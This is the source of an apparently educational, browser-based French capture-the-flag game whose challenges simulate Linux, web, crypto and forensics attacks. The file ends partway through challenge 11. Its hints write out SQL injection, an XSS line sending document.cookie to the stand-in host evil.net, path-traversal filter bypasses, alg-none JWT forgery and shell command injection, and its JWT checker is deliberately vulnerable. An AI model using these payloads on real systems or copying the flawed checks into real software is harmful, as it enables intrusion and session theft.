/* BREACH//LAB — les défis.
   Pour en ajouter un : copie un bloc ci-dessous, change l'id, et génère le hash du flag avec
   `node tools/flag.js "BREACH{ton_flag}"`. Voir CONTRIBUTING.md.

   Champs : id, n (label sur la carte), title, cat, diff (1-4), xp, story (HTML), hints[], hash (sha256 du flag), build(root).
   Les flags sont vérifiés par hash. Comme tout est côté client, un curieux peut tricher : c'est un jeu, pas un coffre-fort. */
(function () {
  'use strict';
  const { esc, el, sleep, dec, rng, Terminal, MiniBrowser, vfsResolve, vfsGet, shell, sqlMatch } = window.Sim;
  const pad = (s, n) => String(s).padEnd(n);

  const CHALLENGES = [

    /* 01 ─────────────────────────────────────────────── */
    {
      id: 'terminal', n: 'SSH', title: 'Premiers pas', cat: 'Linux', diff: 1, xp: 50,
      story: `Tu viens d'obtenir un accès SSH à une machine. Un fichier précieux traîne dans ton dossier personnel… mais il est <b>caché</b>.<br>Tape <code>help</code> pour voir les commandes disponibles.`,
      hints: ['Sous Linux, les fichiers cachés commencent par un point.', '<code>ls</code> ne les montre pas par défaut. Il existe une option pour tout afficher…', '<code>ls -a</code> puis <code>cat</code> sur le fichier suspect.'],
      hash: '206bc73dec7fac3128af6256c56bf334f19149c5be059e21a93c2448122843af',
      build(root) {
        const FLAG = dec('QlJFQUNIe2xzXy1hX2VzdF90b25fYW1pfQ==');
        const st = {
          user: 'recrue', host: 'breach-lab', home: '/home/recrue', cwd: '/home/recrue',
          help: 'Commandes : help, ls [-a] [dossier], cat <fichier>, cd <dossier>, pwd, whoami, clear',
          fs: { home: { recrue: {
            'readme.txt': 'Bienvenue dans BREACH//LAB, recrue.\nTon objectif : trouver le flag. Il a la forme BREACH{...}.\nCopie-le ensuite dans le champ en bas de cette fenêtre.',
            'todo.txt': '- apprendre le hacking\n- boire du café\n- se rappeler que les fichiers cachés commencent par un point',
            docs: { 'notes.md': 'Rien d\'intéressant ici… ou presque.' },
            '.coffre': FLAG,
          } }, etc: { hostname: 'breach-lab' } },
        };
        new Terminal(root, {
          prompt: () => `recrue@lab:${st.cwd.replace('/home/recrue', '~')}$`,
          banner: 'Connecté à breach-lab (Linux 5.15). Tape <b>help</b>.',
          handler: line => shell(line, st),
        });
      },
    },

    /* 02 ─────────────────────────────────────────────── */
    {
      id: 'robots', n: 'WWW', title: 'Le site qui parlait trop', cat: 'Web', diff: 1, xp: 100,
      story: `Un site vitrine tout simple. Les dev ont voulu cacher des trucs aux moteurs de recherche… mais ont-ils pensé aux humains curieux ?<br>Utilise la barre d'URL pour explorer.`,
      hints: ['Un fichier à la racine du site dit aux robots ce qu\'ils ne doivent pas indexer.', 'Essaie <code>/robots.txt</code>.', 'Un dossier « backup » est listé… va voir ce qu\'il contient.'],
      hash: '632e62f8be833c1afee6fbbc1fc5569ad142f08610512f965507330016b359f8',
      build(root) {
        const FLAG = dec('QlJFQUNIe3JvYm90c190eHRfdHJhaGl0X3RvdXR9');
        new MiniBrowser(root, {
          host: 'www.startup-vitrine.fr', start: '/',
          routes: p => {
            if (p === '/' || p === '/index.html') return { status: 200, html: '<h2>🚀 Startup-Vitrine</h2><p>Nous révolutionnons le monde du… truc. Bientôt en ligne !</p><p class="dim">© 2024 — site en construction</p>' };
            if (p === '/robots.txt') return { status: 200, html: '<pre>User-agent: *\nDisallow: /admin-panel/\nDisallow: /backup-2024/\nSitemap: /sitemap.xml</pre>' };
            if (p === '/sitemap.xml') return { status: 200, html: '<pre>&lt;urlset&gt;\n  &lt;url&gt;&lt;loc&gt;/&lt;/loc&gt;&lt;/url&gt;\n&lt;/urlset&gt;</pre>' };
            if (p === '/admin-panel/' || p === '/admin-panel') return { status: 401, html: '<h3>Authentification requise</h3><p>Vous n\'avez pas le droit d\'être ici (mais le dossier d\'à côté est moins bien gardé).</p>' };
            if (p === '/backup-2024/' || p === '/backup-2024') return { status: 200, html: '<h3>Index of /backup-2024/</h3><pre><a href="#" data-go="/">../</a>\n<a href="#" data-go="/backup-2024/site.zip">site.zip</a>          12M\n<a href="#" data-go="/backup-2024/db_dump.sql.bak">db_dump.sql.bak</a>   4K\n<a href="#" data-go="/backup-2024/notes.txt">notes.txt</a>          1K</pre>' };
            if (p === '/backup-2024/site.zip') return { status: 200, html: '<p class="dim">[archive binaire — 12 Mo — rien d\'utile ici]</p>' };
            if (p === '/backup-2024/notes.txt') return { status: 200, html: '<pre>TODO : supprimer ce dossier avant la mise en prod.\nTODO : arrêter de laisser les backups en ligne.</pre>' };
            if (p === '/backup-2024/db_dump.sql.bak') return { status: 200, html: `<pre>-- MySQL dump 10.13\nCREATE TABLE users (id INT, login VARCHAR(32), pass VARCHAR(64));\nINSERT INTO users VALUES (1,'admin','5f4dcc3b5aa765d61d8327deb882cf99');\n-- clé interne laissée par le stagiaire :\n-- ${esc(FLAG)}</pre>` };
            return { status: 404, html: '<h3>404</h3><p>Rien ici. Regarde ce que le site te dit de ne pas regarder 😉</p>' };
          },
        });
      },
    },

    /* 03 ─────────────────────────────────────────────── */
    {
      id: 'crypto', n: 'VAULT', title: 'Poupées russes', cat: 'Crypto', diff: 1, xp: 100,
      story: `Un admin a chiffré un message… en empilant <b>3 transformations</b> simples. Ce n'est pas du vrai chiffrement, juste de l'obfuscation.<br>Utilise la mini-boîte à outils pour défaire les couches, dans le bon ordre.`,
      hints: ['La chaîne ressemble à du texte aléatoire. Les lettres ont peut-être été décalées de 13 positions.', 'Après ROT13, ça ressemble à du Base64 (lettres, chiffres, « = » à la fin).', 'Ordre : ROT13 → Base64 décoder → Inverser.'],
      hash: '811cc07fc7fcf9b9f0b57e53160ce75f064ebb465ce68b834466cc717decfd6e',
      build(root) {
        const CIPHER = 'sKWco3WcoI90MI80AzImLJWsZmS0o3W7FRAOEIWP';
        const rot13 = s => s.replace(/[a-z]/gi, c => { const b = c <= 'Z' ? 65 : 97; return String.fromCharCode(((c.charCodeAt(0) - b + 13) % 26) + b); });
        const tools = {
          'ROT13': rot13,
          'Base64 → texte': s => { try { return atob(s.trim()); } catch (e) { return '⚠ Base64 invalide'; } },
          'Texte → Base64': s => btoa(s),
          'Inverser': s => [...s].reverse().join(''),
          'Hex → texte': s => { try { return s.trim().split(/\s+/).map(h => String.fromCharCode(parseInt(h, 16))).join(''); } catch (e) { return '⚠ hex invalide'; } },
        };
        root.innerHTML = `<div class="chef"><label class="dim">Texte courant</label><textarea class="chef-io" rows="3" spellcheck="false"></textarea><div class="chef-btns"></div><div class="dim chef-hist"></div></div>`;
        const ta = root.querySelector('textarea'), btns = root.querySelector('.chef-btns'), hist = root.querySelector('.chef-hist');
        ta.value = CIPHER; const stack = []; const ops = [];
        const refresh = () => { hist.textContent = ops.length ? 'Opérations : ' + ops.join(' → ') : 'Aucune opération appliquée.'; };
        Object.entries(tools).forEach(([name, fn]) => {
          const b = el('button', 'btn sm', esc(name)); b.type = 'button';
          b.onclick = () => { stack.push(ta.value); ops.push(name); ta.value = fn(ta.value); refresh(); };
          btns.appendChild(b);
        });
        const undo = el('button', 'btn sm ghost', '↶ Annuler'); undo.type = 'button';
        undo.onclick = () => { if (stack.length) { ta.value = stack.pop(); ops.pop(); refresh(); } };
        const reset = el('button', 'btn sm ghost', '⟲ Reset'); reset.type = 'button';
        reset.onclick = () => { stack.length = 0; ops.length = 0; ta.value = CIPHER; refresh(); };
        btns.append(undo, reset); refresh();
      },
    },

    /* 04 ─────────────────────────────────────────────── */
    {
      id: 'sqli', n: 'LOGIN', title: 'Porte dérobée SQL', cat: 'Web', diff: 2, xp: 150,
      story: `La page de connexion d'un intranet construit sa requête SQL en <b>collant ce que tu tapes</b> dedans. Regarde la requête générée en direct sous le formulaire.<br>Connecte-toi en tant qu'<b>admin</b> sans connaître son mot de passe.`,
      hints: ['Le caractère <code>\'</code> ferme la chaîne dans la requête. Que se passe-t-il si tu en mets un ?', 'Tu peux ajouter une condition toujours vraie avec <code>OR 1=1</code>.', 'Essaie <code>admin\'--</code> comme nom d\'utilisateur : <code>--</code> transforme le reste de la requête en commentaire.'],
      hash: '5f19d988a2e73bda3199aa2429a9f0b3b2b04c0336cc97b932d84e9cad24ef73',
      build(root) {
        const FLAG = dec('QlJFQUNIe3NxbF9pbmplY3Rpb25fY2xhc3NpcXVlfQ==');
        const users = [
          { username: 'admin', password: 'Zx9!qR7#vLm2' },
          { username: 'marie', password: 'azerty123' },
          { username: 'bob', password: 'hunter2' },
        ];
        root.innerHTML = `
          <div class="split">
            <form class="loginbox" autocomplete="off">
              <h3>🏢 Intranet MegaCorp</h3>
              <label>Utilisateur<input name="u" spellcheck="false" autocomplete="off" placeholder="admin"></label>
              <label>Mot de passe<input name="p" spellcheck="false" autocomplete="off" placeholder="••••••••"></label>
              <button class="btn" type="submit">Connexion</button>
            </form>
            <div class="panel"><div class="dim">Requête exécutée côté serveur :</div><pre class="sql"></pre><div class="sql-res"></div></div>
          </div>`;
        const form = root.querySelector('form'), pre = root.querySelector('.sql'), res = root.querySelector('.sql-res');
        const render = (u, p) => {
          pre.innerHTML = `<span class="kw">SELECT</span> * <span class="kw">FROM</span> users <span class="kw">WHERE</span> username = '<span class="inj">${esc(u)}</span>' <span class="kw">AND</span> password = '<span class="inj">${esc(p)}</span>';`;
        };
        render('', ''); form.u.addEventListener('input', () => render(form.u.value, form.p.value)); form.p.addEventListener('input', () => render(form.u.value, form.p.value));
        form.addEventListener('submit', e => {
          e.preventDefault();
          const u = form.u.value, p = form.p.value, where = `username = '${u}' AND password = '${p}'`;
          let rows;
          try { rows = users.filter(r => sqlMatch(where, r)); }
          catch (err) { res.innerHTML = `<div class="bad">ERROR 1064 (42000): You have an error in your SQL syntax; ${esc(err.message)}</div><div class="dim">Une erreur de syntaxe = ton entrée est interprétée comme du SQL. Bon signe 😈</div>`; return; }
          if (!rows.length) { res.innerHTML = '<div class="bad">Identifiants incorrects (0 ligne retournée).</div>'; return; }
          const who = rows[0].username;
          res.innerHTML = who === 'admin'
            ? `<div class="good">✔ ${rows.length} ligne(s) retournée(s). Connecté en tant que <b>admin</b>.</div><div class="secret">Panneau d'administration — clé secrète : <b>${esc(FLAG)}</b></div>`
            : `<div class="warn">Connecté en tant que <b>${esc(who)}</b> (simple utilisateur). Tu peux faire mieux : vise le compte admin.</div>`;
        });
      },
    },

    /* 05 ─────────────────────────────────────────────── */
    {
      id: 'idor', n: 'API', title: 'Les factures des autres', cat: 'Web', diff: 2, xp: 150,
      story: `Tu es connecté sur l'API d'une boutique en ligne en tant que <code>recrue@lab.local</code>. Tu as accès à <i>ta</i> facture n°1042. Mais l'API vérifie-t-elle vraiment que la facture est bien la tienne ?`,
      hints: ['Regarde l\'URL : <code>/api/invoices/1042</code>. Et si tu changeais le numéro ?', 'Les identifiants sont séquentiels. Le premier client est souvent… le fondateur.', 'Essaie <code>/api/invoices/1</code>.'],
      hash: '38310a0365116bf0b9a759654f6abf767cff075fa17240ee88c5c2e73a001ded',
      build(root) {
        const FLAG = dec('QlJFQUNIe2lkb3JfbGVzX2lkc19zZXF1ZW50aWVsc30=');
        const names = ['lea', 'hugo', 'zoe', 'nina', 'omar', 'paul', 'sara', 'tom', 'yanis', 'ines'], items = ['Clavier', 'Souris', 'Écran 27"', 'Câble USB-C', 'Webcam', 'Casque', 'Hub USB'];
        const json = o => `<pre>${esc(JSON.stringify(o, null, 2))}</pre>`;
        new MiniBrowser(root, {
          host: 'api.shopzone.io', start: '/api/invoices/1042',
          routes: p => {
            if (p === '/' || p === '/api' || p === '/api/') return { status: 200, html: json({ api: 'ShopZone v2', logged_as: 'recrue@lab.local', my_invoices: [1042] }) };
            const m = p.match(/^\/api\/invoices\/(.+)$/);
            if (!m) return { status: 404, html: json({ error: 'route inconnue' }) };
            if (!/^\d+$/.test(m[1])) return { status: 400, html: json({ error: 'id invalide' }) };
            const id = +m[1];
            if (id === 1042) return { status: 200, html: json({ id: 1042, customer: 'recrue@lab.local', total: '49.90 EUR', items: ['Clavier mécanique'] }) };
            if (id === 1) return { status: 200, html: json({ id: 1, customer: 'founder@shopzone.io', total: '99999.00 EUR', items: ['Serveur de prod'], internal_note: FLAG }) };
            if (id > 1042 || id < 1) return { status: 404, html: json({ error: 'facture introuvable' }) };
            const r = rng(id);
            return { status: 200, html: json({ id, customer: names[(r() * names.length) | 0] + id + '@mail.com', total: (r() * 200 + 5).toFixed(2) + ' EUR', items: [items[(r() * items.length) | 0]] }) };
          },
        });
      },
    },

    /* 06 ─────────────────────────────────────────────── */
    {
      id: 'logs', n: 'LOGS', title: 'Qui a forcé la porte ?', cat: 'Forensic', diff: 2, xp: 150,
      story: `Ce serveur a été compromis cette nuit. Voici son <code>auth.log</code>. Retrouve l'<b>adresse IP de l'attaquant</b> : celle qui a martelé le SSH <i>puis a fini par entrer</i>.<br>Le flag est <code>BREACH{ip}</code>. Utilise le filtre (comme <code>grep</code>).`,
      hints: ['Cherche les connexions réussies : filtre sur <code>Accepted</code>.', 'Plusieurs IP ont échoué. Mais laquelle a échoué des dizaines de fois <i>avant</i> de réussir ?', 'Une IP en 192.168.x.x est interne (un collègue qui s\'est trompé). Cherche une IP publique qui réussit en tant que root.'],
      hash: 'aabf9cf3cee3733399be7bd450e7adc79437b70ab59ff75ca9ec1d2ec8a3df74',
      build(root) {
        const r = rng(1337), ATT = '185.220.101.47', DEC = '45.155.205.233', INT = '192.168.1.23';
        const ev = []; const port = () => 30000 + ((r() * 30000) | 0);
        const users = ['root', 'admin', 'ubuntu', 'test', 'oracle', 'postgres', 'git', 'deploy', 'user', 'pi'];
        const fail = (ip, u, t) => ev.push({ t, m: `Failed password for ${u === 'root' ? '' : 'invalid user '}${u} from ${ip} port ${port()} ssh2` });
        const times = (a, b, n) => Array.from({ length: n }, () => a + r() * (b - a)).sort((x, y) => x - y);
        times(600, 840, 25).forEach(t => fail(ATT, users[(r() * users.length) | 0], t));
        ev.push({ t: 871, m: `Accepted password for root from ${ATT} port ${port()} ssh2` });
        ev.push({ t: 872, m: 'pam_unix(sshd:session): session opened for user root by (uid=0)' });
        times(120, 360, 12).forEach((t, i) => fail(DEC, ['admin', 'guest', 'support'][i % 3], t));
        ev.push({ t: 365, m: `Disconnecting authenticating user admin ${DEC} port ${port()}: Too many authentication failures [preauth]` });
        fail(INT, 'deploy', 200); fail(INT, 'deploy', 214);
        ev.push({ t: 231, m: `Accepted password for deploy from ${INT} port ${port()} ssh2` });
        for (let i = 0; i < 8; i++) ev.push({ t: r() * 1200, m: `Accepted publickey for deploy from 10.0.0.12 port ${port()} ssh2: RSA SHA256:xK3q…` });
        for (let i = 0; i < 6; i++) ev.push({ t: r() * 1200, m: 'pam_unix(cron:session): session opened for user root by (uid=0)' });
        ev.sort((a, b) => a.t - b.t);
        const proc = ev.map((e, i) => {
          const s = Math.floor(e.t) + 10800, hh = String(Math.floor(s / 3600)).padStart(2, '0'), mm = String(Math.floor((s % 3600) / 60)).padStart(2, '0'), ss = String(s % 60).padStart(2, '0');
          const daemon = e.m.startsWith('pam_unix(cron') ? `CRON[${2000 + i}]` : `sshd[${4000 + ((r() * 900) | 0)}]`;
          return `Dec  1 ${hh}:${mm}:${ss} srv-prod-01 ${daemon}: ${e.m}`;
        });
        root.innerHTML = `<div class="loghead"><input class="logq" placeholder="Filtrer (ex: Accepted, root, Failed…)" spellcheck="false" autocomplete="off"><span class="dim logcount"></span></div><div class="log"></div>`;
        const q = root.querySelector('.logq'), box = root.querySelector('.log'), cnt = root.querySelector('.logcount');
        const draw = () => {
          const f = q.value.trim().toLowerCase(); let n = 0, html = '';
          proc.forEach((l, i) => {
            if (f && !l.toLowerCase().includes(f)) return; n++;
            let t = esc(l);
            if (f) t = t.replace(new RegExp(esc(f).replace(/[.*+?^${}()|[\]\\]/g, '\\$&'), 'gi'), m => `<mark>${m}</mark>`);
            html += `<div class="ln"><span class="no">${String(i + 1).padStart(3, '0')}</span>${t}</div>`;
          });
          box.innerHTML = html || '<div class="dim">Aucune ligne.</div>'; cnt.textContent = `${n}/${proc.length} lignes`;
        };
        q.addEventListener('input', draw); draw();
      },
    },

    /* 07 ─────────────────────────────────────────────── */
    {
      id: 'nmap', n: 'NET', title: 'Le port fantôme', cat: 'Réseau', diff: 2, xp: 150,
      story: `Cible : <code>10.13.37.5</code>. Elle a l'air banale, mais un admin y a laissé une <b>porte dérobée</b> sur un port inhabituel.<br>Scanne la machine puis connecte-toi au bon port avec <code>nc</code>.`,
      hints: ['Par défaut, nmap ne teste que les 1000 ports les plus courants.', 'L\'option <code>-p-</code> scanne les 65535 ports.', 'Un port « 31337 » ? C\'est « elite » en leetspeak, un classique des backdoors. Essaie <code>nc 10.13.37.5 31337</code>.'],
      hash: 'e9e72a1956ef328d5a777d5821535373bb87cf2d3781812f6f254e0181ce5d1e',
      build(root) {
        const IP = '10.13.37.5', FLAG = dec('QlJFQUNIe3BvcnRfMzEzMzdfZWxpdGV9');
        new Terminal(root, {
          prompt: () => 'kali@lab:~$',
          banner: 'Machine d\'attaque prête. Cible : <b>10.13.37.5</b>. Tape <b>help</b>.',
          async handler(line, term) {
            const a = line.split(/\s+/), cmd = a[0];
            if (cmd === 'help') return 'Commandes :\n  nmap [-sV] [-p-] <ip>    scanner une machine\n  nc <ip> <port>           se connecter à un port\n  clear';
            if (cmd === 'nmap') {
              const fl = a.slice(1).filter(x => x.startsWith('-')), ip = a.slice(1).find(x => !x.startsWith('-'));
              if (!ip) return 'Usage : nmap [-sV] [-p-] <ip>';
              term.printText('Starting Nmap 7.94 ( https://nmap.org )', 'dim');
              if (ip !== IP) { await sleep(700); return `Note: Host seems down. (${ip} ne répond pas. La cible, c'est ${IP})`; }
              const sv = fl.includes('-sV'), full = fl.includes('-p-');
              if (full) { for (const pc of ['12%', '41%', '76%', '100%']) { term.printText(`Stats: SYN Stealth Scan Timing: ~${pc} done`, 'dim'); await sleep(380); } } else await sleep(600);
              const rows = [['22/tcp', 'ssh', 'OpenSSH 8.2p1 Ubuntu'], ['80/tcp', 'http', 'nginx 1.18.0'], ['443/tcp', 'https', 'nginx 1.18.0']];
              if (full) rows.push(['31337/tcp', 'Elite', '?']);
              let out = `Nmap scan report for ${IP}\nHost is up (0.0021s latency).\n\n` + pad('PORT', 11) + pad('STATE', 7) + pad('SERVICE', 9) + (sv ? 'VERSION' : '') + '\n';
              rows.forEach(r => { out += pad(r[0], 11) + pad('open', 7) + pad(r[1], 9) + (sv ? r[2] : '') + '\n'; });
              out += `\nNmap done: 1 IP address (1 host up) scanned.`;
              return out;
            }
            if (cmd === 'nc') {
              const [ip, port] = [a[1], a[2]];
              if (!ip || !port) return 'Usage : nc <ip> <port>';
              if (ip !== IP) return `nc: connect to ${ip} port ${port} (tcp) failed: No route to host`;
              await sleep(400);
              if (port === '22') return 'SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.5';
              if (port === '80') return 'HTTP/1.1 400 Bad Request\nServer: nginx/1.18.0';
              if (port === '443') return '(connexion TLS requise — ce n\'est pas ici que ça se passe)';
              if (port === '31337') return `╔════════════════════════════╗\n║   BACKDOOR v1.0 — ELITE    ║\n╚════════════════════════════╝\nAccès accordé, boss.\nFLAG: ${FLAG}`;
              return `nc: connect to ${ip} port ${port} (tcp) failed: Connection refused`;
            }
            return `${cmd}: command not found (tape help)`;
          },
        });
      },
    },

    /* 08 ─────────────────────────────────────────────── */
    {
      id: 'xss', n: 'FORUM', title: 'Voler le cookie', cat: 'Web', diff: 3, xp: 200,
      story: `Le moteur de recherche d'un forum <b>réinjecte ta recherche telle quelle</b> dans la page, sans filtrer. Un bot admin consulte les liens qu'on lui envoie, avec sa session active dans <code>document.cookie</code>.<br>Injecte du JavaScript, puis exfiltre le cookie vers ton serveur. <i>(Simulation : aucun code n'est réellement exécuté.)</i>`,
      hints: ['Essaie d\'abord de prouver l\'XSS : <code>&lt;script&gt;alert(1)&lt;/script&gt;</code>', 'Si <code>&lt;script&gt;</code> est filtré dans ta tête : <code>&lt;img src=x onerror=…&gt;</code> déclenche du JS quand l\'image échoue.', 'Envoie le cookie ailleurs : <code>&lt;script&gt;fetch(\'//evil.net/?c=\'+document.cookie)&lt;/script&gt;</code>'],
      hash: 'a454ec1d6615605a60455b7d59a1e5afe6ca267d7c0a9723eff398409f77d1dd',
      build(root) {
        const FLAG = dec('QlJFQUNIe3g1NV9jMDBraWVfc3QwbGVufQ==');
        root.innerHTML = `
          <form class="searchbox"><b>🗨 Forum-Geek</b><input name="q" placeholder="Rechercher…" spellcheck="false" autocomplete="off"><button class="btn sm" type="submit">Chercher</button></form>
          <div class="split">
            <div class="panel"><div class="dim">HTML renvoyé par le serveur :</div><pre class="sql xss-src"></pre></div>
            <div class="panel"><div class="dim">Navigateur de la victime / serveur attaquant :</div><div class="xss-log"></div></div>
          </div>`;
        const form = root.querySelector('form'), src = root.querySelector('.xss-src'), log = root.querySelector('.xss-log');
        const show = q => { src.innerHTML = `&lt;h2&gt;Résultats pour : <span class="inj">${esc(q)}</span>&lt;/h2&gt;\n&lt;p&gt;0 résultat.&lt;/p&gt;`; };
        show('');
        const line = (h, c) => { const d = el('div', 'line ' + (c || ''), h); log.appendChild(d); };
        form.addEventListener('submit', async e => {
          e.preventDefault(); const q = form.q.value; show(q); log.innerHTML = '';
          let js = null;
          const sc = q.match(/<script[^>]*>([\s\S]*?)(<\/script>|$)/i);
          const ev = q.match(/<[a-z][^>]*?\son[a-z]+\s*=\s*("([^"]*)"|'([^']*)'|([^\s>]+))/i);
          if (sc) js = sc[1]; else if (ev) js = ev[2] || ev[3] || ev[4] || '';
          if (js === null) { line('Le texte est affiché tel quel. Aucun script n\'a été exécuté.', 'dim'); return; }
          line('💥 Du JavaScript s\'est exécuté dans le navigateur ! <b>XSS confirmée.</b>', 'good');
          const am = js.match(/alert\(([^)]*)\)/); if (am) line(`<span class="alertbox">⚠ ${esc(am[1].replace(/^['"`]|['"`]$/g, '') || 'undefined')}</span>`);
          const cookie = /document\.cookie/.test(js), exfil = /(fetch|XMLHttpRequest|sendBeacon|new\s+Image|location|\.src\s*=|https?:\/\/|\/\/)/i.test(js);
          if (!cookie) { line('Prochaine étape : le bot admin a une session. Lis-la (<code>document.cookie</code>) et envoie-la à ton serveur.', 'warn'); return; }
          if (!exfil) { line('Tu lis le cookie… mais il reste dans <i>ton</i> navigateur. Il faut l\'envoyer à ton serveur (fetch, Image, location…).', 'warn'); return; }
          line('🤖 [bot-admin] ouverture du lien piégé…', 'dim'); await sleep(900);
          line('🤖 [bot-admin] script exécuté avec la session admin.', 'dim'); await sleep(800);
          line(`🛰 <b>evil.net</b> reçoit : <span class="secret">GET /?c=session=${esc(FLAG)}; role=admin</span>`, 'good');
        });
      },
    },

    /* 09 ─────────────────────────────────────────────── */
    {
      id: 'traversal', n: 'FILES', title: 'Remonter l\'arborescence', cat: 'Web', diff: 3, xp: 200,
      story: `Un service de téléchargement lit des fichiers dans <code>/var/www/files/</code> via <code>/download?file=…</code>. Un WAF « maison » supprime les séquences <code>../</code>… une seule fois.<br>Le secret se trouve dans <code>/var/www/.env</code>.`,
      hints: ['Pour sortir d\'un dossier, on utilise <code>../</code>. Le serveur enlève les <code>../</code>, mais regarde bien comment.', 'Il supprime les occurrences <i>sans recommencer</i>. Que donne <code>....//</code> après suppression de <code>../</code> ?', 'Le dossier est <code>/var/www/files/</code> et le secret est dans <code>/var/www/</code> : un seul niveau à remonter. Essaie <code>....//.env</code>.'],
      hash: '493d3829f2737a7f64d13f985535a70c40af322318441affc5fbb2cd5161eec7',
      build(root) {
        const FLAG = dec('QlJFQUNIe2RvdF9kb3Rfc2xhc2hfYXR0YWNrfQ==');
        const fs = {
          var: { www: { files: { 'rapport_q3.txt': 'Chiffre d\'affaires Q3 : +12%.\nObjectif Q4 : +15%.', 'planning.txt': 'Lundi : réunion\nMardi : déploiement\nVendredi : ne jamais déployer.' }, '.env': `APP_ENV=production\nDB_HOST=db.internal\nDB_PASSWORD=pr0d_p4ss_2024\nSECRET_NOTE=${FLAG}` } },
          etc: { passwd: 'root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\ndeploy:x:1000:1000::/home/deploy:/bin/bash' },
        };
        new MiniBrowser(root, {
          host: 'files.megacorp.local', start: '/download?file=rapport_q3.txt',
          routes: p => {
            const u = new URL(p, 'http://x');
            if (u.pathname === '/' ) return { status: 200, html: '<h3>Fichiers publics</h3><ul><li><a href="#" data-go="/download?file=rapport_q3.txt">rapport_q3.txt</a></li><li><a href="#" data-go="/download?file=planning.txt">planning.txt</a></li></ul>' };
            if (u.pathname !== '/download') return { status: 404, html: '<p>404</p>' };
            const raw = u.searchParams.get('file') || '';
            const clean = raw.split('../').join(''), removed = (raw.length - clean.length) / 3;
            const abs = vfsResolve('/var/www/files/' + clean, '/');
            const n = vfsGet(fs, abs);
            const waf = removed ? `<div class="dim">[waf] ${removed} séquence(s) « ../ » supprimée(s) → <code>${esc(clean)}</code></div>` : '';
            if (typeof n === 'string') return { status: 200, html: `${waf}<div class="dim">Lecture de <code>${esc(abs)}</code></div><pre>${esc(n)}</pre>` };
            if (n && typeof n === 'object') return { status: 403, html: `${waf}<p>${esc(abs)} est un dossier.</p>` };
            return { status: 404, html: `${waf}<p>Fichier introuvable : <code>${esc(abs)}</code></p>` };
          },
        });
      },
    },

    /* 10 ─────────────────────────────────────────────── */
    {
      id: 'jwt', n: 'AUTH', title: 'Token en carton', cat: 'Web', diff: 4, xp: 300,
      story: `L'API d'authentification te donne un <b>JWT</b> avec le rôle <code>user</code>. Tu veux accéder à <code>/admin</code>. Tu ne connais pas la clé de signature… mais le serveur est-il aussi strict qu'il en a l'air sur l'algorithme ?<br>Un JWT = <code>header.payload.signature</code>, chaque partie en Base64url.`,
      hints: ['Décode le header et le payload avec la boîte à outils (Base64url → texte). Tu verras <code>"role":"user"</code>.', 'Modifie le payload : <code>"role":"admin"</code>. Mais la signature ne correspondra plus…', 'Spec JWT : <code>"alg":"none"</code> = pas de signature. Certains serveurs mal codés l\'acceptent. Forge <code>header.payload.</code> (avec le point final, signature vide).'],
      hash: '323304f7a0a2d7eeaadc933b2af1262a018d59ee6ce7de46d432a83e196a56bf',
      build(root) {
        const FLAG = dec('QlJFQUNIe2FsZ19ub25lX2dhbWVfb3Zlcn0=');
        const b64u = s => btoa(s).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
        const b64d = s => atob(s.replace(/-/g, '+').replace(/_/g, '/') + '='.repeat((4 - (s.length % 4)) % 4));
        const SIG = 'k3Jx9QpL0mW2vTz8aN5rYbC7uHd1EoGsFiXq4lMtZwA';
        const token = [b64u('{"alg":"HS256","typ":"JWT"}'), b64u('{"user":"guest","role":"user","iat":1733000000}'), SIG].join('.');
        const server = tok => {
          const parts = tok.trim().split('.');
          if (parts.length < 2) return { s: 400, m: 'Token mal formé (attendu : header.payload.signature)' };
          let h, p; try { h = JSON.parse(b64d(parts[0])); p = JSON.parse(b64d(parts[1])); } catch (e) { return { s: 400, m: 'Token illisible (base64 ou JSON invalide)' }; }
          const alg = String(h.alg || '');
          if (alg.toLowerCase() === 'none') { /* BUG volontaire : la signature est ignorée */ }
          else if (alg === 'HS256') { if (parts[2] !== SIG) return { s: 401, m: 'Signature invalide.' }; }
          else return { s: 400, m: `Algorithme non supporté : ${alg}` };
          if (p.role === 'admin') return { s: 200, m: `Bienvenue ${p.user || '?'} sur /admin\nFLAG: ${FLAG}` };
          return { s: 403, m: `403 Forbidden — le rôle « ${p.role} » est insuffisant.` };
        };
        root.innerHTML = `
          <div class="panel"><div class="dim">Ton token actuel :</div><pre class="jwt"><span class="j1">${esc(token.split('.')[0])}</span>.<span class="j2">${esc(token.split('.')[1])}</span>.<span class="j3">${esc(token.split('.')[2])}</span></pre></div>
          <div class="panel"><div class="dim">Boîte à outils Base64url</div>
            <textarea class="chef-io jin" rows="2" spellcheck="false" placeholder="colle ici un morceau de token, ou du JSON"></textarea>
            <div class="chef-btns"><button type="button" class="btn sm bd">Base64url → texte</button><button type="button" class="btn sm be">texte → Base64url</button></div>
            <textarea class="chef-io jout" rows="2" readonly></textarea></div>
          <div class="panel"><div class="dim">Requête : <code>GET /admin</code> avec <code>Authorization: Bearer …</code></div>
            <div class="row"><input class="jtok" spellcheck="false" autocomplete="off" placeholder="header.payload.signature"><button type="button" class="btn sm go">Envoyer</button></div>
            <pre class="jres"></pre></div>`;
        const $ = s => root.querySelector(s);
        $('.jtok').value = token;
        $('.bd').onclick = () => { try { $('.jout').value = b64d($('.jin').value.trim()); } catch (e) { $('.jout').value = '⚠ Base64url invalide'; } };
        $('.be').onclick = () => { $('.jout').value = b64u($('.jin').value); };
        $('.go').onclick = () => { const r = server($('.jtok').value); $('.jres').className = 'jres ' + (r.s === 200 ? 'good' : 'bad'); $('.jres').textContent = `HTTP ${r.s}\n${r.m}`; };
      },
    },

    /* 11 ─────────────────────────────────────────────── */
    {
      id: 'cmdi', n: 'PING', title: 'Ping de la mort', cat: 'Linux', diff: 4, xp: 300,
      story: `Un outil web « ping as a service » exécute <code>ping -c 1 &lt;ton entrée&gt;</code> côté serveur. Le flag est dans <code>/root/flag.txt</code>, mais tu ne tournes que sous <code>www-data</code>.<br>Injecte une commande, explore, puis <b>élève tes privilèges</b>.`,
      hints: ['En shell, <code>;</code> permet d\'enchaîner une deuxième commande. Essaie <code>127.0.0.1; whoami</code>.', 'Explore avec <code>; ls /root</code> et <code>; cat /root/flag.txt</code>… « Permission denied ». Tu n\'es pas root.', '<code>; sudo -l</code> liste ce que tu peux exécuter en root sans mot de passe. Utilise-le à ton avantage.'],
      hash: '40376c338eb9208d9fbfc37ca844a6f20bf04070cd955a8d20e791b1bd50c82b',
      build(root) {
